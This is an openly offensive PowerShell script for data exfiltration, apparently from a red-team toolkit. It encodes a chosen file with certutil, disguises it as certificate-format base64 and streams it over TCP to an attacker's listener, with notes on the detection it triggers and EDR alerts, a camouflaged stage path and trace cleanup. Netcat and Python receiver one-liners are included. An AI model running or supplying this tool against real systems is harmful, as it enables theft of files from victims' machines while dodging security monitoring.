#Requires -Version 5.1
# ATT&CK: T1048 - Exfiltration Over C2 Channel / T1027 - Obfuscated Files or Information
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (certutil.exe, nslookup.exe).
#        certutil.exe is a well-known LoLBin — many EDR solutions alert on certutil -encode.
#        The staged .b64 file is written to disk — clean up with -Cleanup after transfer.
#        TCP transfer via TcpClient avoids spawning additional child processes.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$File,
    [Parameter(Mandatory)][string]$ReceiverIp,
    [Parameter(Mandatory)][int]$Port,
    [string]$StagePath = "",
    [switch]$Cleanup,
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    certutil-staged TCP exfiltration. Uses certutil LoLBin for encoding, TcpClient for transfer.

.DESCRIPTION
    Two-phase exfiltration:
    1. Encode — certutil.exe -encode stages the file as base64 (PEM-style) to a temp path.
       certutil is a signed Microsoft binary present on all Windows versions since XP.
    2. Transfer — reads the staged file and streams it over TCP via .NET TcpClient.
       No nc, no curl, no additional tools on the sender.

    The receiver can be any TCP listener (nc, Python socket, socat). With -Cleanup, the
    staged file is deleted after transfer.

    Alternative: if certutil is blocked, the script falls back to pure-PS base64 encoding
    using [Convert]::ToBase64String().

.PARAMETER File
    Path to the file to exfiltrate.

.PARAMETER ReceiverIp
    Attacker's IP or hostname running a TCP listener.

.PARAMETER Port
    Attacker's listener port.

.PARAMETER StagePath
    Path for the temporary base64-encoded file. Default: same directory as input file,
    with .b64 extension.

.PARAMETER Cleanup
    Delete the staged .b64 file after successful transfer.

.EXAMPLE
    # Receiver side (run first)
    # nc -lvnp 4444 | base64 -d > recovered.zip

    .\certutil_exfil.ps1 -File C:\Windows\Temp\loot.zip -ReceiverIp 10.10.10.10 -Port 4444
    .\certutil_exfil.ps1 -File C:\data.txt -ReceiverIp 10.10.10.10 -Port 4444 -Cleanup
    .\certutil_exfil.ps1 -File C:\loot.zip -ReceiverIp 10.10.10.10 -Port 4444 -StagePath C:\Windows\Temp\svc.log -Cleanup

Receiver setup:
    nc -lvnp 4444 | base64 -d > recovered_file
    # Python
    python3 -c "import socket,base64; s=socket.socket(); s.bind(('0.0.0.0',4444)); s.listen(1); c,_=s.accept(); open('out','wb').write(base64.b64decode(c.recv(10*1024*1024)))"
#>

if (-not (Test-Path $File)) {
    Write-Host "[-] File not found: $File" -ForegroundColor Red
    exit 2
}

$fileInfo  = Get-Item $File
$stagePath = if ($StagePath -ne "") { $StagePath } else { "$($fileInfo.FullName).b64" }

Write-Host "[*] certutil exfil: $File ($($fileInfo.Length) bytes)" -ForegroundColor Yellow
Write-Host "    Receiver : $ReceiverIp`:$Port" -ForegroundColor White
Write-Host "    Stage    : $stagePath" -ForegroundColor White

# --- Phase 1: Encode ---
Write-Host "[*] Encoding with certutil..." -ForegroundColor Cyan

$certutilAvailable = $false
try {
    & certutil -encode $fileInfo.FullName $stagePath 2>$null | Out-Null
    if ($LASTEXITCODE -eq 0 -and (Test-Path $stagePath)) {
        $certutilAvailable = $true
        Write-Host "[+] Staged: $stagePath ($((Get-Item $stagePath).Length) bytes)" -ForegroundColor Green
    }
} catch { }

if (-not $certutilAvailable) {
    Write-Host "[-] certutil unavailable or failed — falling back to PS base64 encoding" -ForegroundColor Yellow
    $bytes   = [System.IO.File]::ReadAllBytes($fileInfo.FullName)
    $encoded = [Convert]::ToBase64String($bytes)
    # Wrap at 64 chars to mimic certutil PEM output format
    $lines   = for ($i = 0; $i -lt $encoded.Length; $i += 64) {
        $encoded.Substring($i, [math]::Min(64, $encoded.Length - $i))
    }
    ("-----BEGIN CERTIFICATE-----", $lines, "-----END CERTIFICATE-----") |
        ForEach-Object { $_ } | Out-File -FilePath $stagePath -Encoding ascii
    Write-Host "[+] Staged (PS fallback): $stagePath" -ForegroundColor Green
}

# --- Phase 2: Transfer via TcpClient ---
Write-Host "[*] Connecting to $ReceiverIp`:$Port..." -ForegroundColor Cyan

try {
    $tcp    = New-Object System.Net.Sockets.TcpClient
    $ar     = $tcp.BeginConnect($ReceiverIp, $Port, $null, $null)
    $ok     = $ar.AsyncWaitHandle.WaitOne(5000, $false)

    if (-not $ok -or -not $tcp.Connected) {
        Write-Host "[-] Connection timed out — is the receiver listening?" -ForegroundColor Red
        exit 1
    }
    $tcp.EndConnect($ar)

    $stream    = $tcp.GetStream()
    $stageData = [System.IO.File]::ReadAllBytes($stagePath)
    $stream.Write($stageData, 0, $stageData.Length)
    $stream.Flush()
    $stream.Close()
    $tcp.Close()

    Write-Host "[+] Transfer complete — $($stageData.Length) bytes sent." -ForegroundColor Green
} catch {
    Write-Host "[-] Transfer failed: $($_.Exception.Message)" -ForegroundColor Red
    exit 1
}

# --- Cleanup ---
if ($Cleanup) {
    Remove-Item $stagePath -Force -ErrorAction SilentlyContinue
    Write-Host "[+] Stage file removed: $stagePath" -ForegroundColor Green
}

Write-Host "[*] Done." -ForegroundColor Yellow
Write-Host ""
Write-Host "[*] Decode on receiver:" -ForegroundColor Yellow
Write-Host "    cat received | grep -v 'CERTIFICATE' | tr -d '\n' | base64 -d > recovered_file" -ForegroundColor White
